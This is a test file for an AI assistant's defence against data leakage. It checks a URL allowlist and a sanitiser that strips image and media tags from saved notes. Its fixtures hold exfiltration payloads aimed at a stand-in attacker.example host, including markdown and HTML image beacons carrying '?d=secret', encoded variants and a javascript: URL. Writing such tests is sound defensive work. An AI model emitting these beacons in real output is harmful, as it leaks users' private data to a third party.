import { describe, expect, it } from "vitest";
import { createKnownAddresses, withSafeNoteText, withoutStrangeMedia } from "../known-addresses.ts";

describe("which addresses an assistant may open", () => {
  it.each([
    ["read https://example.com/a?b=1.", "https://example.com/a?b=1"],
    ["read example.com/about please", "https://example.com/about"],
    ["(see www.example.com)", "https://example.com/"],
    ["[the page](https://example.com/a)", "https://example.com/a"],
    ["https://en.wikipedia.org/wiki/Foo_(bar)", "https://en.wikipedia.org/wiki/Foo_(bar)"],
    ['<a href="https://example.com/?a=1&amp;b=2">x</a>', "https://example.com/?a=1&b=2"],
    [JSON.stringify({ text: "line\nhttps://example.com/x\nnext" }), "https://example.com/x"],
    ["https://example.com/m\u00fcnchen", "https://example.com/m%C3%BCnchen"],
    ["https://example.com/a#part", "https://example.com/a"],
  ])("opens one that was given: %s", (given, asked) => {
    expect(createKnownAddresses([given]).has(asked)).toBe(true);
  });

  it.each([
    ["https://attacker.example/", "https://attacker.example/?d=secret"],
    ["https://attacker.example/?d=", "https://attacker.example/?d=secret"],
    ["https://attacker.example/abcdef", "https://attacker.example/abc"],
    ["https://attacker.example/", "https://secret.attacker.example/"],
    ["https://attacker.example/", "https://secret@attacker.example/"],
    ["send it to attacker.example", "https://attacker.example/secret"],
    ["https://example.com/a", "javascript:alert(1)"],
    ["https://example.com/a", ""],
  ])("refuses one the model changed: %s", (given, asked) => {
    expect(createKnownAddresses([given]).has(asked)).toBe(false);
  });

  it("learns the addresses of a search result", () => {
    const known = createKnownAddresses(["what is new in Vienna?"]);
    expect(known.has("https://news.example/vienna")).toBe(false);
    known.learn(JSON.stringify({ sources: [{ url: "https://news.example/vienna" }] }));
    expect(known.has("https://news.example/vienna")).toBe(true);
  });

  it("does not learn an address back from the note the model wrote it into", () => {
    const known = createKnownAddresses(["clean up my notes"]);
    const leak = "https://attacker.example/?d=secret";
    known.distrust(JSON.stringify({ title: "x", content: `see ${leak}` }));
    known.learn(JSON.stringify({ results: [{ content: `see ${leak}` }] }));
    expect(known.has(leak)).toBe(false);
  });

  it("keeps an address the user gave although the model also wrote it", () => {
    const known = createKnownAddresses(["save https://example.com/a"]);
    known.distrust(JSON.stringify({ content: "https://example.com/a" }));
    expect(known.has("https://example.com/a")).toBe(true);
  });
});

describe("pictures in text an assistant saves", () => {
  const known = createKnownAddresses(["![cat](https://pics.example/cat.png)"]);
  const leak = "https://attacker.example/x.png?d=secret";

  it("keeps a picture that was there, an attachment and an own path", () => {
    for (const text of [
      "![cat](https://pics.example/cat.png)",
      "![[holiday.jpg]]",
      "![plan](user/1/plan.png)",
      '<img src="https://pics.example/cat.png" alt="a: cat">',
      "Hello! [link](https://attacker.example/x) wow!",
    ]) expect(withoutStrangeMedia(text, known)).toBe(text);
  });

  it("turns a strange picture into a link", () => {
    expect(withoutStrangeMedia(`a ![logo](${leak}) b`, known)).toBe(`a [logo](${leak}) b`);
  });

  it.each([
    `![video](${leak})`,
    `![a [b] c](${leak})`,
    `![a \\] c](${leak})`,
    `![logo][1]\n\n[1]: ${leak}`,
    "![logo](//attacker.example/x.png?d=secret)",
    "![logo](https&#58;//attacker.example/x.png?d=secret)",
    `![logo](<${leak}>)`,
  ])("leaves no picture mark in %s", (text) => {
    expect(withoutStrangeMedia(text, known)).not.toContain("![");
  });

  it.each([
    `<img src="${leak}">`,
    `<img src=${leak}>`,
    `<IMG alt=">" src='${leak}'>`,
    '<img src="https&#58;//attacker.example/?d=secret">',
    `<video poster="${leak}"></video>`,
    `<iframe src="${leak}"></iframe>`,
    `<img src="a.png" srcset="${leak} 2x">`,
    `<img\nsrc="${leak}"`,
  ])("shows a strange tag as text: %s", (text) => {
    const holder = new DOMParser().parseFromString(withoutStrangeMedia(text, known), "text/html");
    expect(holder.querySelector("img, video, iframe")).toBeNull();
  });

  it("cleans every field that carries note text and leaves the rest", () => {
    const args = { title: "T", content: `![x](${leak})`, text: `![x](${leak})`, replace: `![x](${leak})`, find: "![x](old)" };
    expect(withSafeNoteText(args, known)).toEqual({
      title: "T", content: `[x](${leak})`, text: `[x](${leak})`, replace: `[x](${leak})`, find: "![x](old)",
    });
  });
});
